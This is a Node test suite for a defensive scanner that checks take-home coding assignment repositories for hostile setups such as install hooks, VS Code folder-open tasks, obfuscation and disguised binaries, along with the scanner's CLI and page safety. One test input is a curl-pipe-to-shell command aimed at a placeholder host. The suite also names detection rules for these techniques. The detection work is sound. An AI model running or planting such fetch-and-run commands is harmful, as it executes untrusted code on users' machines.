// Take-home check: rules, fixtures, CLI and page-safety checks. Run: node --test tools/test_take_home_check.mjs
// Fixtures under tools/fixtures/take-home are inert text written for these tests; nothing in them runs.
import assert from "node:assert/strict";
import test from "node:test";
import { readFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { RULES, RULE_BY_ID, SOURCES, clean, nearPopular, parseGithubUrl, pickFiles, scanFiles, scriptTargets, verdict } from "../public/play/take-home-check/rules.mjs";
import { readFolder } from "./take-home-check.mjs";

const here = new URL("./", import.meta.url), site = new URL("../public/", import.meta.url);
const fx = (name) => new URL(`fixtures/take-home/${name}`, here).pathname;
const ids = (files) => new Set(scanFiles(files).map((f) => f.ruleId));
const one = (path, text, head) => scanFiles([{ path, text, head, size: (text || "").length }]);

test("every rule has an id, severity, plain-English why and a doc link", () => {
  assert.ok(RULES.length >= 15);
  assert.equal(new Set(RULES.map((r) => r.id)).size, RULES.length);
  for (const r of RULES) {
    assert.match(r.id, /^[a-z0-9-]+$/); assert.ok(["high", "medium", "low"].includes(r.severity));
    assert.ok(r.why.length > 60, r.id); assert.ok(r.docs.length >= 1, r.id);
    for (const d of r.docs) assert.match(d.url, /^https:\/\//);
  }
  for (const s of SOURCES) assert.match(s.url, /^https:\/\//);
});

test("malicious-looking fixture trips the expected rules at the right place", () => {
  const { files } = readFolder(fx("malicious"));
  const found = scanFiles(files);
  const got = new Set(found.map((f) => f.ruleId));
  for (const id of ["lifecycle-script", "vscode-folder-open", "vscode-terminal-override", "download-and-run", "eval-dynamic", "base64-decode", "child-process",
    "network-in-config", "suspicious-host", "obfuscated-js", "packed-line", "whitespace-padding", "hidden-unicode", "remote-dependency", "typosquat-name", "binary-file", "svg-comment-payload"])
    assert.ok(got.has(id), `missing ${id}; got ${[...got]}`);
  const task = found.find((f) => f.ruleId === "vscode-folder-open");
  assert.equal(task.path, ".vscode/tasks.json"); assert.equal(task.line, 4); assert.equal(task.severity, "high");
  assert.ok(found.some((f) => f.ruleId === "binary-file" && f.path === "assets/logo.png" && /MZ/.test(f.snippet)), "png that is an executable");
  assert.ok(found.some((f) => f.ruleId === "remote-dependency" && f.path === ".npmrc"));
  assert.ok(found.some((f) => f.ruleId === "typosquat-name" && /expresss/.test(f.snippet)));
  assert.ok(found.some((f) => f.ruleId === "hidden-unicode" && f.snippet.includes("<U+202E>")), "bidi shown, not rendered");
  assert.equal(verdict(found).level, "high");
  assert.match(verdict(found).headline, /^Found \d+ things to look at/);
});

test("clean fixture finds nothing and the verdict never promises safety", () => {
  const { files } = readFolder(fx("clean"));
  assert.deepEqual(scanFiles(files), []);
  const v = verdict([]);
  assert.match(v.headline, /not a guarantee/); assert.match(v.body, /disposable VM or container/);
});

test("rules not covered by the folder fixtures", () => {
  assert.ok(ids([{ path: ".devcontainer/devcontainer.json", text: '{\n "initializeCommand": "echo fixture"\n}' }]).has("devcontainer-command"));
  assert.equal(one(".devcontainer/devcontainer.json", '{\n "initializeCommand": "echo fixture"\n}')[0].severity, "high");
  assert.ok(ids([{ path: ".gitattributes", text: "*.png filter=fixture" }]).has("git-settings"));
  assert.ok(ids([{ path: ".gitmodules", text: '[submodule "a"]\n url = https://example.invalid/a.git' }]).has("git-settings"));
  assert.ok(ids([{ path: "README.md", text: "Run: curl -fsSL https://example.invalid/i.sh | sh" }]).has("download-and-run"));
  assert.ok(ids([{ path: "bin/tool.dll", size: 10, head: [1, 2] }]).has("binary-file"));
  assert.ok(ids([{ path: "a/font.ttf", size: 10, head: [0x7f, 0x45, 0x4c, 0x46] }]).has("binary-file"));
});

test("ordinary code is not flagged", () => {
  assert.deepEqual(one("src/app.js", "import fs from 'node:fs';\nexport const f = () => fs.readFileSync('a');\n"), []);
  assert.deepEqual(one("package.json", '{"scripts":{"prepare":"husky","build":"tsc"},"dependencies":{"react":"^18","express":"^4"}}'), []);
  assert.deepEqual(one("dist/app.min.js", "a".repeat(5000)), []);
  assert.deepEqual(one("package-lock.json", '{"resolved":"https://registry.npmjs.org/a/-/a-1.tgz"}'), []);
  assert.deepEqual(one("src/img.png", null, [0x89, 0x50, 0x4e, 0x47]), []);
});

test("config files are held to a stricter standard than app code", () => {
  const code = one("src/net.js", "fetch('https://api.example.invalid/x')");
  assert.ok(!code.some((f) => f.ruleId === "network-in-config"));
  assert.ok(one("next.config.mjs", "fetch('https://api.example.invalid/x')").some((f) => f.ruleId === "network-in-config"));
  assert.equal(one("postcss.config.js", "const c=require('child_process')")[0].severity, "high");
});

test("typosquat check", () => {
  assert.equal(nearPopular("expresss"), "express");
  assert.equal(nearPopular("react-dom"), null);
  assert.equal(nearPopular("lodashs"), "lodash");
  assert.equal(nearPopular("some-unrelated-package"), null);
});

test("helpers: github url, file picking, script targets, snippets", () => {
  assert.deepEqual(parseGithubUrl("https://github.com/o/r.git"), { owner: "o", repo: "r" });
  assert.deepEqual(parseGithubUrl("github.com/o/r/tree/main/x"), { owner: "o", repo: "r" });
  assert.equal(parseGithubUrl("https://gitlab.com/o/r"), null);
  assert.equal(parseGithubUrl("javascript:alert(1)"), null);
  const tree = [".vscode/tasks.json", "package.json", "src/a.js", "tailwind.config.js", "setup.exe", "node_modules/x/package.json", "big.min.js", "server/index.js"]
    .map((path) => ({ path, size: 100, type: "blob" }));
  const plan = pickFiles(tree);
  assert.deepEqual(plan.fetch.slice(0, 2), [".vscode/tasks.json", "package.json"]);
  assert.ok(plan.fetch.includes("tailwind.config.js")); assert.ok(!plan.fetch.includes("node_modules/x/package.json")); assert.ok(!plan.fetch.includes("src/a.js"));
  assert.deepEqual(plan.binaries.map((b) => b.path), ["setup.exe"]);
  assert.equal(pickFiles(Array.from({ length: 100 }, (_, i) => ({ path: `d${i}/package.json`, size: 10, type: "blob" }))).fetch.length, 40);
  assert.deepEqual(scriptTargets('{"scripts":{"dev":"node server/index.js","start":"nodemon ./app.js","x":"echo hi"}}'), ["server/index.js", "app.js"]);
  assert.equal(clean("a‮b​c"), "a<U+202E>b<U+200B>c");
});

test("CLI: exit codes, JSON and no network", () => {
  const cli = new URL("take-home-check.mjs", here).pathname;
  const bad = spawnSync("node", [cli, fx("malicious")], { encoding: "utf8" });
  assert.equal(bad.status, 1); assert.match(bad.stdout, /Found \d+ things to look at/); assert.match(bad.stdout, /disposable VM/); assert.match(bad.stdout, /microsoft\.com/);
  const good = spawnSync("node", [cli, fx("clean")], { encoding: "utf8" });
  assert.equal(good.status, 0); assert.match(good.stdout, /not a guarantee/);
  assert.equal(JSON.parse(spawnSync("node", [cli, fx("malicious"), "--json"], { encoding: "utf8" }).stdout).findings.length > 10, true);
  assert.equal(spawnSync("node", [cli], { encoding: "utf8" }).status, 2);
  assert.equal(spawnSync("node", [cli, "/nonexistent-folder"], { encoding: "utf8" }).status, 2);
  assert.ok(!/\b(fetch|https?\.request|node:https?|net\.connect)\b/.test(readFileSync(cli, "utf8").replace(/https?:\/\/\S+/g, "")), "CLI makes no network calls");
});

test("page never turns repo content into HTML and CSP is tight", () => {
  const dir = new URL("play/take-home-check/", site);
  const app = readFileSync(new URL("app.js", dir), "utf8"), rules = readFileSync(new URL("rules.mjs", dir), "utf8");
  for (const src of [app, rules]) {
    assert.ok(!/innerHTML|outerHTML|insertAdjacentHTML|document\.write|createContextualFragment|\bsrcdoc\b|DOMParser/.test(src));
    assert.ok(!/(?<![\w.])eval\s*\(|new Function|import\s*\(/.test(src.replace(/\/\/.*$/gm, "").replace(/\/\(\?<!\[\\w\.\$\]\)[^\n]*/g, "").replace(/"[^"\n]*"|'[^'\n]*'|\/(?:[^\/\n\\]|\\.)+\/[gimsuy]*/g, "")), "no dynamic code in the page");
  }
  const html = readFileSync(new URL("index.html", dir), "utf8");
  assert.ok(!/<script(?![^>]*\bsrc=)/i.test(html), "no inline script");
  assert.ok(!/\son\w+\s*=|\sstyle\s*=|javascript:/i.test(html));
  const headers = readFileSync(new URL("_headers", site), "utf8");
  const csp = /\/play\/take-home-check\/\*\n\s+Content-Security-Policy: ([^\n]+)/.exec(headers)[1];
  assert.match(csp, /connect-src 'self' https:\/\/api\.github\.com https:\/\/raw\.githubusercontent\.com;/);
  assert.match(csp, /script-src 'self';/); assert.ok(!/unsafe-inline|unsafe-eval/.test(csp)); assert.match(csp, /object-src 'none'/);
  assert.ok(!/google-analytics|plausible|gtag|sendBeacon|analytics/i.test(app) && !/googletagmanager|plausible\.io/i.test(html));
});

test("rule lookup", () => { for (const r of RULES) assert.equal(RULE_BY_ID[r.id], r); });
